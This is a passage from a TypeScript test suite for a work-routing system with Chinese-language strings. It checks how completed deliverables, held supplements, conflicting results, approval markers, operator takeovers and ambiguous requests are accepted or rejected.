    expect(await editWork('stale',matter,[{...op,op:'accept'}])).toMatchObject({state:'rejected'})
    expect(runtime.store.tickets.get(t.id)?.ended).toBeFalsy()
  })
  it('keeps a held supplement queryable without hiding the completed operation from Worker acceptance',async()=>{
    const {queueDispatch}=await import('../src/core/matter-decisions.ts')
    const {holdDispatch}=await import('../src/app/delivery-commands.ts')
    const {result}=await invoke('route_commit',await plan(await startDirect({},'已交付',true)))
    await runtime.idle()
    const t=runtime.store.tickets.list()[0]!, matter=t.matterId!
    const root=result.operations[0].operation
    // Pre-fix rows can have no parent. Keep the decision and hold reason intact.
    runtime.store.atomic(()=>{
      const deferred={kind:'note',id:'supplement',text:'未发送的新材料',at:t.updatedAt}
      runtime.store.db.prepare("INSERT INTO matter_decision VALUES(?,?,?,'supply',?,?)").run(
        'late',matter,'late',JSON.stringify({ticket:t.id,deferred,authorization:t.mandate.authorization}),t.updatedAt)
      queueDispatch(runtime.store.db,t,'late','supply','late-op',deferred)
      holdDispatch(runtime.store,'late-op','原执行已结束')
    })
    const held=(await invoke('operations_get',{id:'late-op'})).result
    expect(held).toMatchObject({state:'held',reason:'原执行已结束'})
    const receipt=(await invoke('operations_get',{id:root})).result
    expect(receipt).toMatchObject({operation:root,state:'completed',report:'review',summary:'已交付'})
    expect((await invoke('route_commit',{commandId:'accept-original',reason:'核对原执行与未发材料',
      changes:[{op:'accept',ticket:t.id,matter,assignment:receipt.assignment}]})).result.state).toBe('applied')
    const duplicate=await editWork('duplicate-accept',matter,[{op:'accept',ticket:t.id,assignment:receipt.assignment}])
    expect(duplicate.operations).toMatchObject([{state:'already_decided'}])
    expect(runtime.store.db.prepare('SELECT count(*) n FROM result_decision').get()?.n).toBe(1)
    expect(runtime.store.db.prepare("SELECT state FROM matter_dispatch WHERE id='late-op'").get()?.state).toBe('held')
  })
  it('rejects acceptance of a conflicting terminal result without recording a verdict',async()=>{
    const {result}=await invoke('route_commit',await plan(await startDirect({},'分析结论与依据',true)))
    await runtime.idle()
    const t=runtime.store.tickets.list()[0]!
    const db=runtime.store.db
    db.prepare("UPDATE matter_dispatch SET receipt=json_set(coalesce(receipt,'{}'),'$.resultConflict',1) WHERE id=?")
      .run(result.operations[0].operation)
    const decision=await editWork('accept-conflict',t.matterId!,[{op:'accept',ticket:t.id,assignment:t.assignments.at(-1)!.id}])
    expect(decision).toMatchObject({state:'rejected',reason:expect.stringContaining('结果版本冲突')})
    expect(runtime.store.tickets.get(t.id)!.ended).toBeUndefined()
    expect(db.prepare('SELECT 1 FROM result_decision WHERE ticket=?').get(t.id)).toBeUndefined()
  })
  it.each([
    ['DSH_WAITING {"for":"提供方","what":"新一轮样本"}',false],
    ['DSH_QUESTION {"requiresApproval":false,"question":"需要再查其他环境吗？"}',false],
    ['DSH_QUESTION {"requiresApproval":true,"question":"允许修改？"}',true],
  ] as const)('checks completed evidence independently of report state %s',async(marker,blocked)=>{
    const c=await plan(await startDirect({},'分析结论与证据\n'+marker,true))
    await invoke('route_commit',c)
    await runtime.idle()
    const t=runtime.store.tickets.list()[0]!,last=t.assignments.at(-1)!
    expect(last.report?.state).toBe('waiting')
    const action={op:'accept',ticket:t.id,assignment:last.id}
    const result=await editWork('check-wait',t.matterId!,[action])
    expect(result,result.reason).toMatchObject(blocked?{state:'rejected',reason:expect.stringContaining('审批')}:{state:'applied'})
    expect(runtime.store.tickets.get(t.id)?.ended?.outcome).toBe(blocked?undefined:'completed')
    expect(runtime.store.db.prepare('SELECT * FROM result_decision').all()).toHaveLength(blocked?0:1)
  })
  it('lets the matter Worker accept a completed deliverable without a second model',async()=>{
    const workspace=await startDirect({},'分析结论与依据',true)
    const c=await plan(workspace)
    const {result}=await invoke('route_commit',c)
    expect(result.state).toBe('applied')
    await runtime.idle()
    const t=runtime.store.tickets.list()[0]!, matter=t.matterId!
    const {result:r,policy}=await latest()
    vi.spyOn(runtime['collection'],'codexBusinessTurns').mockResolvedValue([{
      id:'turn-0',by:'dsh',status:'completed',startedAt:Date.now(),endedAt:Date.now(),text:request,
      items:[{type:'commandExecution',status:'completed',id:'test',command:'npm test',exitCode:0,aggregatedOutput:'passed'}],
    }])
    expect((await invoke('operations_get',{id:result.operations[0].operation})).result).toMatchObject({
      doneWhen:['给出原因和证据'],evidence:{turn:'turn-0',latest:true,checks:[{command:'npm test',output:'passed'}]}})
    const {result:accepted}=await invoke('route_commit',{commandId:'accept',reason:'已核对报告与依据',
      expected:{policy,matters:{[matter]:r.recentMatters.find((m:any)=>m.id===matter).revision}},
      changes:[{op:'accept',matter,ticket:t.id,assignment:t.assignments.at(-1)!.id}]})
    expect(accepted).toMatchObject({state:'applied'})
    expect(runtime.store.tickets.get(t.id)!.ended?.outcome).toBe('completed')
    expect(runtime.store.db.prepare('SELECT * FROM main_review').all()).toHaveLength(0)
  })
  it.each(['trusted','cross','opening'])('verifies an exact operator result after topic change, source=%s',async mode=>{
    const cross=mode==='cross'
    const accessFor=Collection.prototype.assessmentAccess
    vi.spyOn(Collection.prototype,'assessmentAccess').mockImplementation(async function(this:Collection,source){
      return source==='codex'?{source,connection:'local',generation:'a',principal:'me',waterline:1000}:accessFor.call(this,source)
    })
    const c=await plan(await startDirect({},'等待样本。\nDSH_WAITING {"for":"提供方","what":"样本"}',true))
    expect((await invoke('route_commit',c)).result.state).toBe('applied')
    await runtime.idle()
    const ticket=runtime.store.tickets.list()[0]!,matter=ticket.matterId!
    const end=Date.now()
    const thread=cross?'another':DIRECT_THREAD
    const checks:unknown[]=[]
    let composerText='请继续复核证据'
    const provider=vi.spyOn(runtime['collection'],'codexBusinessTurns').mockImplementation(async(_,ref,_since,authorizedTicket)=>{
      if(authorizedTicket!==(ref===DIRECT_THREAD?ticket.id:'sibling'))return
      return [
      {id:'turn-0',by:'dsh' as const,status:'completed' as const,startedAt:end-100,endedAt:end-80,items:[]},
      {id:'turn-1',by:'operator' as const,status:'completed' as const,revision:'v1',text:composerText,startedAt:end-70,endedAt:end,items:checks,final:'报告及测试证据'},
      {id:'turn-2',by:'operator' as const,status:'completed' as const,revision:'v2',startedAt:end+1,endedAt:end+3,items:[],final:'另一个问题'}
    ].filter(x=>ref===thread||x.id==='turn-0') as any})
    const session=String(runtime.store.db.prepare('SELECT session FROM matter_worker WHERE matter=?').get(matter)?.session)
    const lookup=()=>runtime['inbox'].tools(session).find(x=>x.name==='operator_result')!.execute(
      {ticket:ticket.id,fragment:'result-assistant'},new AbortController().signal) as Promise<any>
    await expect(lookup()).rejects.toThrow()
    const assessment=runtime['collection'].assessment!
    const access=await runtime['collection'].assessmentAccess('codex')
    expect(access).toBeTruthy()
    const db=runtime.store.db
    const workspace=ticket.codexTarget!.workspace
    for(const [i,role] of ['user','assistant'].entries()){
      db.prepare("INSERT INTO assessment_input(id,source,scope,seq,ref,version,conversation,turn_id,added,status,due) VALUES(?,'codex',?,?,?,'v1',?,'turn-1',0,'done',0)")
        .run(role,key('codex',access!.connection,access!.principal,access!.generation),999+i,role,thread)
      db.prepare("INSERT INTO assessment_result VALUES(?,?,'batch',0,'main-v5',?,1,NULL)").run('result-'+role,role,JSON.stringify({outcome:'existing',target:matter,start:0,end:7}))
      db.prepare("INSERT INTO codex_observation VALUES(?,?,?,?,?,?)").run(role,workspace,role,+(role==='user'),key('报告及测试证据'),JSON.stringify({status:'completed',final:key('报告及测试证据')}))
    }
    expect(await assessment.ownsTurn(thread,'turn-1',matter)).toBe(true)
    if(cross){
      await expect(lookup()).rejects.toThrow('跨会话')
      db.prepare("INSERT INTO matter_decision VALUES('sibling',?,'sibling','open',?,?)").run(matter,JSON.stringify({ticket:'sibling'}),ticket.updatedAt)
      runtime.store.tickets.save({...ticket,id:'sibling',decisionId:'sibling',assignments:ticket.assignments.map(a=>({...a,id:'other-'+a.id}))})
      db.prepare("INSERT INTO codex_ticket_binding VALUES('sibling',?)").run(JSON.stringify({workspace,threadId:thread}))
    }
    const operation=db.prepare('SELECT id FROM matter_dispatch WHERE ticket=?').get(ticket.id)!.id
    const inspect=async()=> (await invoke('operations_get',{id:operation})).result
    expect((await inspect()).takeovers).toEqual([])
    await expect(lookup()).rejects.toThrow('验证依据')
    checks.push({type:'CommandExecution',id:'check',command:'npm test',status:'completed',exitCode:0,aggregatedOutput:'passed'})
    if(mode==='opening'){
      const detail={turn:'turn-1',principal:'me',rolloutIdentity:'original',origin:'operator',initiatedBy:'operator'}
      const first={id:'user',kind:'user-message',group:thread,at:end-69,text:composerText,detail:{...detail,nativeId:'first'}}
      const record=(seq:number,value:object)=>db.prepare("INSERT INTO collection_record VALUES(?,'codex','local',?,?,?,0,?,?)")
        .run(seq,(value as any).id,end,end,workspace,JSON.stringify(value))
      record(998,{id:'start',kind:'turn-started',group:thread,at:end-70,detail})
      record(999,first)
      const normalized=normalize({...first,seq:999,added:end,source:'codex'},'local')!
      if(normalized.kind!=='message')throw Error('unexpected kind')
      normalized.workspace=workspace
      const {seq,observedAt,...semantic}=normalized
      const version=createHash('sha256').update(JSON.stringify(semantic)).digest('hex')
      db.prepare("UPDATE assessment_input SET version=? WHERE id='user'").run(version)
      const original=runtime['collection'].normalizedAt.bind(runtime['collection'])
      vi.spyOn(runtime['collection'],'normalizedAt').mockImplementation(async(source,a,n)=>source==='codex'&&n===999?normalized:original(source,a,n))
      const input=(position:number)=>db.prepare("UPDATE codex_observation SET trusted=0,value=? WHERE input='user'").run(
        JSON.stringify({status:'unknown',position,gaps:['unverified-input'],final:key('报告及测试证据')}))
      input(1)
      await expect(lookup()).rejects.toThrow('本人输入')
      input(0)
      composerText='另一个项目的请求'
      expect((await inspect()).takeovers).toEqual([])
      await expect(lookup()).rejects.toThrow('本人输入')
      composerText=first.text
      const valid=await lookup()
      expect(valid.opening).toEqual({fragment:'result-user',version})
      record(1001,{...first,detail:{...first.detail,identityConflict:true}})
      expect(await editWork('conflicted-opening',matter,[{op:'accept',ticket:ticket.id,assignment:ticket.assignments.at(-1)!.id,resultRef:valid.resultRef}]))
        .toMatchObject({state:'rejected',reason:expect.stringContaining('本人输入')})
      db.prepare('DELETE FROM collection_record WHERE seq=1001').run()
    }
    const view=await inspect()
    expect(view.takeovers).toMatchObject(cross?[]:[{turn:'turn-1',fragment:'result-assistant',summary:'报告及测试证据'}])
    expect(view.guidance).toContain('doneWhen')
    expect(view.guidance).toContain('accept')
    expect(JSON.stringify(view)).not.toContain('另一个问题')
    const {resultRef}=await lookup()
    const action={op:'accept',ticket:ticket.id,assignment:ticket.assignments.at(-1)!.id,resultRef}
    expect((await editWork('stale',matter,[{...action,resultRef:'old.'+'result-assistant'}])).state).toBe('rejected')
    const accepted=await editWork('verified',matter,[action])
    expect(accepted,accepted.reason).toMatchObject({state:'applied'})
    expect(provider).toHaveBeenCalledWith(workspace,thread,undefined,cross?'sibling':ticket.id)
    expect((await editWork('same-takeover',matter,[action])).operations).toMatchObject([{state:'already_decided'}])
    if(mode==='opening')expect(db.prepare("SELECT trusted FROM codex_observation WHERE input='user'").get()?.trusted).toBe(0)
    expect(db.prepare('SELECT thread,turn FROM external_result').get()).toEqual({thread,turn:'turn-1'})
    expect(db.prepare('SELECT outcome FROM result_decision').all()).toEqual([{outcome:'accept'}])
    expect(db.prepare('SELECT turn FROM matter_dispatch').get()?.turn).toBe('turn-0')
  })
  it('rejects missing provider, changed original and untrusted inputs',async()=>{
    await (await restart()).ready
    const command=await plan('/test')
    const result=(await invoke('route_commit',command)).result
    expect(result).toMatchObject({state:'rejected',reason:expect.stringContaining('没有配置 Codex')})
    const changed={...command,commandId:'changed',changes:command.changes.map(a=>({...a,request:'其他'}))}
    await expect(invoke('route_commit',changed)).rejects.toThrow('request')
    const old=enter()
    enter(old)
    enter(prompt(),false)
    enter(prompt(),true,Date.now()-300000)
    for(const kind of ['system','dsh-superagent','forwarded','compact-checkpoint']){
      const m=prompt()
      enter({...m,source:{...m.source,kind}})
    }
    expect((await invoke('messages_search')).result.items).toHaveLength(2)
  })
  it('blocks paused reads and preserves verified history after resume',async()=>{
    await (await restart()).ready
    enter()
    const original=await latest()
    await runtime.settings.pause(true,'panel')
    await expect(invoke('messages_search')).rejects.toThrow('lease')
    await runtime.settings.pause(false,'panel')
    expect((await latest()).result.event).toBe(original.result.event)
  })
  it('retains one ambiguous fragment across restart, then attaches the answer and original together',async()=>{
    await (await restart()).ready
    const {policy}=await invoke('changes_list')
    const created=(await invoke('route_commit',{commandId:'two',expected:{policy},reason:'两件未决故障',changes:[
      {op:'create',local:'a',title:'提交超时'},{op:'create',local:'b',title:'切片卡住'}]})).result
    enter({...prompt(),content:[{type:'text',text:'那个 Bug 修一下吧'}]})
    const {result:first}=await latest()
    expect(first.recentMatters.map((m:any)=>m.title)).toEqual(expect.arrayContaining(['提交超时','切片卡住']))
    const defer={commandId:'defer',expected:{policy,events:{[first.event]:first.version}},reason:'尚未区分',changes:[
      {op:'defer',event:first.event,missing:'提交超时还是切片卡住？'}]}
    expect((await invoke('route_commit',defer)).result.state).toBe('applied')
    await (await restart(runtime.machine,null)).ready
    enter({...prompt(),content:[{type:'text',text:'是提交接口那件'}]})
    const {result:answer}=await latest()
    const context=(await invoke('matters_search',{event:answer.event})).result
    expect(context.unresolved).toHaveLength(1)
    expect(runtime.store.tickets.list()).toHaveLength(0)
    const original=(await latest(first.event)).result,matter=created.locals.a
    const commit={commandId:'resolve',expected:{policy,events:{[original.event]:original.version,[answer.event]:answer.version},
      matters:{[matter]:context.items.find((m:any)=>m.id===matter).revision}},reason:'回答指明提交接口',
      changes:[original,answer].map(x=>({op:'attach',matter,event:x.event}))}
    expect((await invoke('route_commit',commit)).result.state).toBe('applied')
    expect((await invoke('matters_search',{event:answer.event})).result.unresolved).toHaveLength(0)
    expect(runtime.store.tickets.list()).toHaveLength(0)
  })
  it('revises a commitment from investigation to repair without project rules',async()=>{
    const workspace=await startDirect({},'已修复并通过回归',true)
    const {policy}=await invoke('changes_list'),commitment='修正返回值并验证'
    const seed=(await invoke('route_commit',{commandId:'seed',expected:{policy},reason:'已核实缺陷',changes:[
      {op:'create',local:'x',title:commitment},{op:'update',matter:'x',commitments:[commitment]}]})).result
    const matter=seed.locals.x
    const action={matter,targetRef:workspace,evidence:[{commitment}],doneWhen:['返回正确数值']}
    const run=async(commandId:string,change:object)=>{
      const m=(await invoke('matters_search',{matter})).result.items[0]
      const c={commandId,reason:commitment,changes:[{matter,...change}],expected:{policy,matters:{[matter]:m.revision}}}
      const {result}=await invoke('route_commit',c)
      expect(result,result.reason).toMatchObject({state:'applied'})
      await runtime.idle()
      if(result.operations.length)return (await invoke('operations_get',{id:result.operations[0].operation})).result
    }
    const read=await run('read',{...action,op:'open',goal:'定位'})
    const t=runtime.store.tickets.list()[0]!
    expect(read).toMatchObject({state:'completed',matter,assignment:t.assignments[0]!.id,
      revision:(await invoke('matters_search',{matter})).result.items[0].revision})
    const repair=await run('repair',{...action,op:'revise',ticket:t.id,assignment:read.assignment,goal:commitment,
      evidence:[{commitment},{report:t.id}]})
    expect(repair).toMatchObject({state:'completed',matter,assignment:runtime.store.tickets.get(t.id)!.assignments[1]!.id})
    expect(repair.assignment).not.toBe(read.assignment)
    const calls=readFileSync(join(directory,'codex-direct-calls.jsonl'),'utf8').trim().split('\n').map(line=>JSON.parse(line))
    expect(calls.map(c=>c.name)).toEqual(['start_codex_thread','start_codex_thread'])
    expect(calls[1].prompt).toContain(commitment)
    await run('accept',{op:'accept',ticket:t.id,assignment:repair.assignment})
    expect(runtime.store.tickets.get(t.id)!.ended?.outcome).toBe('completed')
  })
})
